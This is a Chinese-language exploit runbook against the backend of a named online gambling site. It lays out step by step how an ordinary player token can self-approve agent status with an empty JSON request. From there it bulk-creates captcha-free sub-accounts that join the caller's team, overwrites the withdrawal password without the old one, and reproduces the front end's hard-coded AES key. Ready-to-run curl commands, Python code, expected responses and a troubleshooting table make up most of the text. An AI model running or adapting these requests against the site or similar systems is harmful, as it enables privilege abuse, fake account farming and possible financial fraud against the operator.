# 9ytg19.com 同后端：代理审批状态客户端自助翻越 → 无验证码建下级账号并自动入团队

## 0. 前置条件
- 任意一个**普通玩家**有效会话 token（`user_type=2` / `iz_agent=false` / `approval_status=-1`），**不需要**代理身份或后台权限。
- 目标域：主站 302 落点（本目标 `9ytg19.com` → `https://h5.9yyl9.com`），同后端 `tenant=1082`。
- 固定请求头（缺 tenant/token 会退化成 4001 或串租户）：
  `token: <玩家token>` / `Tenant: 1082` / `Souce: game-h5`（站方就是这个拼写）/ `l: zh-CN` / `v: 2.0.0`
- 限速 ≥3s/req；`requests` 用 `trust_env=False`，`curl` 用 `--noproxy '*'`，UA 用正常 Chrome。

## 1. 先做三档 oracle 定层（防把 SPA 兜底当穿透）
| 探测 | 预期回显 | 含义 |
|---|---|---|
| `GET /api/platform/agent/new-agent-front/c` | 200/88B `{"code":500,"message":"Request method 'GET' is not supported"}` | 真实 POST-only handler |
| `POST /api/platform/agent/new-agent-front/c`（无 body） | 200/276B `Required request body is missing: ... AgentFrontController.applyAgent(net.ubet.common.core.domain.ApplyAgentReq, jakarta.servlet.http.HttpServletRequest)` | 方法与 Controller+DTO 全限定名一起返回，确认打对了 |
| 同请求去掉 `token` | 94B `code:4001` | 鉴权前置在位 |
| `POST /api/platform/agent/new-agent-front/zzz-nonexistent` | 115B `No static resource ...` | 未部署路径基线 |

## 2. 决定性命中：空 JSON 即被受理
```bash
curl -sk --noproxy '*' -X POST "https://h5.9yyl9.com/api/platform/agent/new-agent-front/c" \
  -H "token: $T" -H 'Tenant: 1082' -H 'Souce: game-h5' -H 'l: zh-CN' -H 'v: 2.0.0' \
  -H 'Content-Type: application/json' --data '{}'
# → 200/61B {"code":200,"message":"success","status":"success","data":{}}
```
服务端对申请内容**零校验**：`ApplyAgentReq` 内的 `user_realname/user_mobile/telegram/whatsapp/user_email` 一个都不传也 success。
前端静态契约同样宽松：控制层 `post("/agent/new-agent-front/c",{data:a})` 原样透传 body；调用点只提交上述 5 个资料字段；且租户 1082 在前端白名单里，真实姓名也非必填、Telegram/WhatsApp/Email 输入框直接隐藏。

## 3. 状态推进：-1 → 1，跳过待审态
```bash
# 申请前 GET /api/platform/agent/new-agent-front/a
{"code":200,...,"data":{"approval_status":-1,"need_apply":true,"balance":0.0,"id":<uid>,"referral_code":"..."}}   # 200/609B
# 申请后再次 GET
{"code":200,...,"data":{"approval_status":1, "need_apply":true,"balance":0.0,"id":<uid>}}                        # 200/608B
```
`-1 → 1` 一步到底，没有 0「等待审核」中间态；无审批记录、无人工审核痕迹。

## 4. 审批一翻，建号接口立刻放行
口令加密（前端 `aesEncoded`）：**AES-ECB，key = MD5("momo2024") 的 hex 串，PKCS7，base64**。
```python
import base64, hashlib
from Crypto.Cipher import AES
def aes_enc(plain: str) -> str:
    key = hashlib.md5(b"momo2024").hexdigest().encode()
    n = 16 - len(plain.encode()) % 16
    return base64.b64encode(AES.new(key, AES.MODE_ECB).encrypt(plain.encode() + bytes([n]) * n)).decode()
```
```bash
curl -sk --noproxy '*' -X POST "https://h5.9yyl9.com/api/platform/agent/transfer/o" \
  -H "token: $T" -H 'Tenant: 1082' -H 'Souce: game-h5' -H 'Content-Type: application/json' \
  --data '{"use_encrypt":true,"user_name":"<NEWUSER>","password":"<aesEncoded>"}'
# → 200/1285B {"code":200,"status":"success","data":{"id":<新uid>,"user_login":"<NEWUSER>",
#    "user_pass":"<调用者uid>", ...}}
```
- 申请前同请求是 `code:2008 / agent.approvalStatus.wrong`（78B）；审批推进后该门消失。
- 佣金档位（`grades/set_vos/quick_lottery`）一个都不用传，也能建号。
- `user_name` 可任意循环换名，无图形码/行为验证码闸门 → 可批量建号。
- 建出的账号可直接登录（登录环节另有 captcha，那是另一条闸）。

## 5. 团队关系成立（三发对照，缺一不可）
```bash
GET /api/platform/agent/transfer/l          # 建号前 data{agent_num:0,user_num:0} → 建号后 user_num:1
GET /api/platform/agent/transfer/r/<新uid>  # 200/292B，data 数组含 [{"user_id":<自身uid>},{"user_id":<新uid>}]
GET /api/platform/agent/transfer/r/<自身uid> # 对照：200/82B code:2006「查询对象不是团队成员」
GET /api/platform/agent/transfer/r/999999999 # 对照：同上（非法 uid 与自身同形，证明 2006 = 非团队成员）
```
→ 新账号**自动**计入调用者团队，组织结构由客户端自助伪造。

## 6. 附带：提款密码可免旧密码覆盖（下一步上分的唯一前置）
```bash
POST /api/platform/agent/transfer/q
  {"password":"<aesEncoded(新提款密码)>","confirm_password":"<同上>","use_encrypt":true}
# → 200/61B {"code":200,"message":"success"}
GET /api/platform/agent/transfer/p   # → data:true
```
全程无旧密码、无短信/邮箱验证码。

## 7. 判定边界（不要夸大）
**已确证**：任意普通玩家零资料自助把代理审批状态推到 1，因此获得建号能力并自动形成团队成员关系；整链无人工审批、无审批记录、无 captcha。
**未确证**：新建账号能否通过登录侧 captcha；`/agent/transfer/s` 上分是否真能让余额增加。所以本条判「权限授予 + 注册验证链绕过 + 组织结构伪造」，**不是入金闭环**。

资金读数如实记录：`profile coin=0.0000 / score=0 / user_type=2` 全程不变；`GET /finance/withdraw/info` 逐字节不变（`coin=0.0000 / available_withdrawal=0.0000`）；`/new-agent-front/a` 的 `balance` 恒 0.0。

## 8. 已证否：profile 端点做金额/身份篡改（别再试）
`POST /api/platform/user/profile/v2.0/modify` 的 `UserProfileModifyReq` 是**白名单 DTO**：
- 用合规昵称穿过后，直接标量实投 `coin="99999"` / `iz_agent=false` / `user_type=1`，三发全部返回 **200/61B 同一 sha**（与空操作响应同形），写后 14 项回读逐字段零变化 → 金额与身份字段在 Jackson 绑定阶段即被丢弃。
- body 里的 `id` / `user_id` 同样不在 DTO 内；横写实测写入恒落 token 所属账号。
- 唯一副作用：未提供字段按 `null` 覆盖（可把自己的 `user_realname` / `device_code` 置空），属低危资料完整性缺陷。
> 结论：想走「改用户资料字段 → 加余额/提权」这条线，在本后端原理不通，别浪费预算。

## 9. 失败时的常见原因
| 回显 | 原因 / 处置 |
|---|---|
| `code:2008` / `agent.approvalStatus.wrong` | 审批未推进（第 2 步没生效或被修复）；先回读 `/a` 看 `approval_status` |
| `code:10001` / `info missing` | `transfer/o` body 缺字段；至少要 `use_encrypt` + `user_name` + `password`（AES 密文 base64，别传明文） |
| 94B `code:4001` | token 缺失/失效，或漏了 `Tenant` 头 |
| 115B `No static resource ...` | 路径拼错（不是真实 handler），注意前缀是 `/api/platform/agent/...` |
| 200/276B `Required request body is missing` | 这是**正判据**（真实 handler），不是失败 |
| `{}` 返回 400/参数校验错误 | 服务端已加必填校验，视为已修复 |
| 口令登录不了新号 | 口令加密算法/填充写错；确认 key=MD5("momo2024") 的 **hex 字符串**（32 字节）而非原始摘要 |

## 10. 证伪条件
若后台存在独立人工审核队列且 `approval_status=1` 仅为「已提交」语义（还需另一字段才真生效），或 `transfer/o` 建出的账号无法登录 / 不计入真实团队，则本条应下调为「审批展示字段可写 + 账号记录脏数据」。